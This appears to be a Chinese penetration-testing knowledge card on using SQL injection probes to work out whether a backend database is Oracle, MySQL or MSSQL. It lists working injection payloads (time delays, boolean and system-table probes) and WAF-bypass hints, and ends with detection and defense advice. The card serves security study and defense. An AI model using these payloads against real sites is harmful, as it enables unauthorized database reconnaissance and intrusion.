---
id: web-generic-sqli-db-fingerprint-oracle-mysql-mssql
title: SQL 注入数据库指纹清单：用 Oracle/MySQL/MSSQL 特有函数、系统表、注释与语法差异判断后端 DBMS
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-db-fingerprint-oracle-mysql-mssql
tags:
- web
- sqli
- fingerprint
- oracle
- mysql
- mssql
- database
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V993
  verified_at: '2026-11-21T18:10:47+08:00'
  notes: '已对照原文与图1-4核对：MSSQL waitfor delay/top/sysobjects/current_user=dba、Oracle dual 必需/nvl2/sys.user_tables/ORA- 报错/||、MySQL #/current_date/now()/information_schema/BENCHMARK/隐式连接等指纹清单与原文一致；图1 sql-shell 实测 current_user=user=CQSFSK 佐证。原文未写数据库/系统版本。未验证点：未实际复现各 payload。'
url: /docs/web/generic/sqli/web-generic-sqli-db-fingerprint-oracle-mysql-mssql/
draft: false
kb_aliases:
- 数据库类型判断
- DBMS 指纹
- Oracle 注入判断
- MySQL 注入判断
- MSSQL 注入判断
- waitfor delay 判断 mssql
- nvl2 判断 oracle
- benchmark 判断 mysql
---

## 一句话结论

SQL 注入拿到可观察响应（延时、报错、布尔差异或回显）后，用各数据库独有的语法与内置对象做“支持/不支持”探测即可判断后端 DBMS：MSSQL 看 `waitfor delay`、`top`、`sysobjects`、`current_user=dba`；Oracle 看 `from dual` 必需性、`nvl2`、`sys.user_tables`、`ORA-xxxxx` 报错与 `||` 连接；MySQL 看 `#` 注释、`current_date`/`now()`、`information_schema.tables`、`BENCHMARK` 延时、隐式字符串连接与 `--` 后必须跟空格。

## 原理

- 不同数据库的关键字、函数、系统表和注释规则不同：同一段 SQL 在目标 DBMS 上能执行并返回预期结果，在其他数据库上报语法/对象不存在错误。攻击者把“查询是否按预期执行”当作指纹 oracle。
- **MSSQL 特有**：
  - 延时：`id=1';waitfor delay '0:0:5' --`，响应延迟约 5 秒即为 MSSQL。
  - `TOP` 子句：`id=1' and (select top 1 'aaa')='aaa`。
  - 系统表 `sysobjects`：`id=1' and (select count(*) from sysobjects)>0 and '1'='1`。
  - `current_user` 在 MSSQL 中可判断 DBA 权限（返回 `dba` 说明是 DBA）。
  - 报错信息形如 `Microsoft ODBC Database Engine`。
  - 字符串连接用 `+`；单独的 `--` 即为注释。
- **Oracle 特有**：
  - `select` 必须带表名，非真实表查询需 `from dual`；`id=1' and (select 'aaa' from dual)='aaa` 成功、省略 `from dual` 报语法错即可判别。
  - `nvl2(expr1,expr2,expr3)`：第一个参数非空返回第二个，为空返回第三个；`id=1' and (select nvl2('a','aaa','b') from dual)='aaa`。
  - 系统表/视图 `sys.user_tables`：`id=1' and (select count(*) from sys.user_tables)>0 and '1'='1`。
  - 报错形如 `ORA-01756: quoted string not properly terminated`、`ORA-00933: SQL command not properly ended`。
  - `current_user` 等价于 `select user from dual`（返回当前用户）；字符串连接用 `||`。
- **MySQL 特有**：
  - `#` 是 MySQL 独有注释：`id=1' and 1=1 #`；且 MySQL 的 `--` 必须后跟空格才是注释。
  - 时间函数 `CURRENT_DATE`、`now()`：`id=1' and (select now())='aaa`。
  - 系统表 `information_schema.TABLES`：`id=1' and (select count(*) from information_schema.TABLES)>0 and '1'='1`。
  - 延时函数 `BENCHMARK(count, expr)`：`id=1' and (select BENCHMARK(100000,MD5('ADMIN'))) and '1'='1`，执行次数越大延迟越明显。
  - 隐式字符串连接 `select 'a' 'bc'` 结果为 `abc`；`select user()` 与 `current_user` 一致。
- **辅助判别**：`len()` 在 MSSQL/Oracle 存在、MySQL 没有；`select '123'` 在 MySQL/MSSQL 合法、Oracle 需 `from dual`。把多个特征组合起来判断，避免单一 payload 被 WAF 或业务过滤误导。

## 触发条件

- 存在 SQL 注入点，且响应可观察：报错回显、布尔真假差异、时间延迟或 UNION 回显。
- 数据库账号能访问相应系统表/视图或执行内置函数（权限不足的报错本身也是指纹）。
- WAF 未拦截所选指纹 payload；若被拦截，可用注释、大小写、编码等绕过或改用短函数存在性探测。

## 利用步骤

1. 先发通用探针（如 `and 1=1`、`and 1=2`）确认注入与响应差异特征。
2. 按“延时/关键字/系统表/函数/注释/字符串连接”逐项发送候选 payload，优先用不会破坏业务的布尔或延时形式。
3. 观察每一类的响应：延迟约 5 秒 → MSSQL `waitfor delay`；`top`/`sysobjects` 正常 → MSSQL；`from dual` 必需、`nvl2` 正常、`ORA-` 报错 → Oracle；`#` 注释、`now()`、`information_schema`、`BENCHMARK` 延时 → MySQL。
4. 交叉验证 2-3 个特征后再下结论；结合报错信息中的驱动/方言字符串（`ORA-`、`Microsoft ODBC`、MySQL 语法错误）辅助。
5. 确认 DBMS 后选择对应利用路径：元数据枚举、报错/布尔/时间盲注、堆叠查询、文件读写或命令执行函数。

## PoC

```sql
-- MSSQL
id=1';waitfor delay '0:0:5' --
id=1' and (select top 1 'aaa')='aaa
id=1' and (select count(*) from sysobjects)>0 and '1'='1

-- Oracle
id=1' and (select 'aaa' from dual)='aaa
id=1' and (select nvl2('a','aaa','b') from dual)='aaa
id=1' and (select count(*) from sys.user_tables)>0 and '1'='1

-- MySQL
id=1' and 1=1 #
id=1' and (select now())='aaa
id=1' and (select count(*) from information_schema.TABLES)>0 and '1'='1
id=1' and (select BENCHMARK(100000,MD5('ADMIN'))) and '1'='1
```

```text
# 字符串连接差异
MySQL : select 'a' 'bc'        -> abc
Oracle: select 'a' || 'bc'     -> abc
MSSQL : select 'a' + 'bc'      -> abc
```

## 变体与关联

- 与 [[web-generic-sqli-db-fingerprint-postgres-dameng-gaussdb]] 互补：该卡覆盖 PostgreSQL/达梦/GaussDB 的版本函数与系统视图，本卡覆盖 Oracle/MySQL/MSSQL 的常用判别清单。
- WAF 拦截指纹关键字时：使用 `/**/` 与大小写混写（如 `anD`）、URL/Unicode 编码、版本注释，或改用函数存在性/报错差异；参见 WAF 绕过类卡片。
- 变体：用 `select 1 from <系统表> limit 1`、`select count(*) from <系统表>` 等存在性查询做布尔判断；用 `sleep()`（MySQL）、`pg_sleep()`（PostgreSQL）、`waitfor delay`（MSSQL）、`dbms_pipe.receive_message`（Oracle）做时间盲注指纹。
- 边界：注入点无回显、无布尔差异、无报错且 WAF 拦截所有指纹关键字时，需改用时间盲注/带外通道；权限极低的账号访问系统表报权限错误时，可把错误类型本身作为判断依据。

## 检测与防御

- 检测：请求参数中出现 `waitfor delay`、`top 1`、`sysobjects`、`nvl2`、`from dual`、`sys.user_tables`、`information_schema`、`BENCHMARK`、`current_date`、`now()` 等指纹组合；同一参数短时间内出现多种方言探针；数据库返回语法/对象不存在错误但 HTTP 响应正常。
- 防御：参数化查询/预编译，禁止拼接；数据库账号最小权限，限制系统表/视图与高危函数访问；关闭详细报错回显，统一错误页；WAF 对多方言指纹与函数组合做检测。
